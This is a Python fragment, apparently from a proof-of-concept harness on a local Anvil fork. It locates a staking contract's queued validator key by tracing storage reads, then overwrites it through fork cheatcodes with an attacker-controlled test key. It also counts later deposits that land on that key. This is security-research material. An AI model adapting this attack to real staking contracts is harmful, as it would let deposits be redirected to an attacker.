# finds where a contract stores the key in line, by the SLOADs of a trial deposit, and swaps it for a test key
def sloads(h):
    t=f.rpc('debug_traceTransaction',[h,{'disableMemory':True,'enableReturnData':False}]); assert 'structLogs' in t,str(t)[:200]; L=t['structLogs']; adr=[None]; o=[]
    for i,s in enumerate(L):
        if s['op']=='SLOAD' and i+1<len(L): o.append((s['depth'],int(s['stack'][-1],16),int(L[i+1]['stack'][-1],16)))
    return o
def fresh(v,go,cr,amt=32*G,own=None,mark=''):
    # go(): sends the deposit; own: the contract that stores the keys
    sn=f.rpc('evm_snapshot',[]); x=go(); assert x['ok'],why(x); m=len(EV); note(x); e=EV[m]; del EV[m:]; S_=sloads(x['transactionHash']); f.rpc('evm_revert',[sn]); old=e['pubkey']; own=own or v
    c=cr or e['withdrawal_credentials']; sg=e['signature']; pk=pre(mark); pb=bytes(pk); n=0
    ro,rn=droot(S.BLSPubkey(old),c,e['amount'],sg),droot(pk,c,e['amount'],sg)
    for a,b in ((old[:32],pb[:32]),(old[32:]+bytes(16),pb[32:]+bytes(16)),(ro,rn)):
        for s in {s for _,s,w_ in S_ if w_==int.from_bytes(a,'big')}: f.rpc('anvil_setStorageAt',[own,'0x'+s.to_bytes(32,'big').hex(),'0x'+b.hex()]); n+=1
    lo=2**128-1
    for s,w_ in {(s,w_) for _,s,w_ in S_ if w_&lo==int.from_bytes(old[32:],'big')}: f.rpc('anvil_setStorageAt',[own,'0x'+s.to_bytes(32,'big').hex(),'0x'+((w_&~lo)|int.from_bytes(pb[32:],'big')).to_bytes(32,'big').hex()]); n+=1   # the last 16 bytes, stored at the low end
    h_=int.from_bytes(old[32:],'big')
    for s,w_ in {(s,w_) for _,s,w_ in S_ if w_>>128==h_ and w_&lo}: f.rpc('anvil_setStorageAt',[own,'0x'+s.to_bytes(32,'big').hex(),'0x'+((int.from_bytes(pb[32:],'big')<<128)|(w_&lo)).to_bytes(32,'big').hex()]); n+=1   # or packed before the signature
    import hashlib; ho,hn=hashlib.sha256(old).digest(),hashlib.sha256(pb).digest(); A={s for _,s,_ in S_}   # a status kept by the key's hash moves with it
    for s in A:
        for d in range(-6,7):
            q=(s+d)%2**256; t=int.from_bytes(k_(ho+q.to_bytes(32,'big')),'big')
            if t in A: v0=next(w_ for _,z,w_ in S_ if z==t); f.rpc('anvil_setStorageAt',[own,'0x'+k_(hn+q.to_bytes(32,'big')).hex(),'0x'+v0.to_bytes(32,'big').hex()]); n+=1; break
        else: continue
        break
    assert n>=2,n
    print('   first in line: key',old.hex()[:16],'…; swapped for a test key in',n,'storage slots, which stands for its recovered secret; the attacker puts 1 ETH on it with his own withdrawal address'); return pk
def hit(x,pk,who):
    m=len(EV); note(x); z=[e for e in EV[m:] if e['pubkey']==bytes(pk)]; print('  ',who+':',x['ok'] or why(x),'deposits',len(EV)-m,'on the attacker\'s key',sum(e['amount'] for e in z)/1e9,'ETH',flush=True)
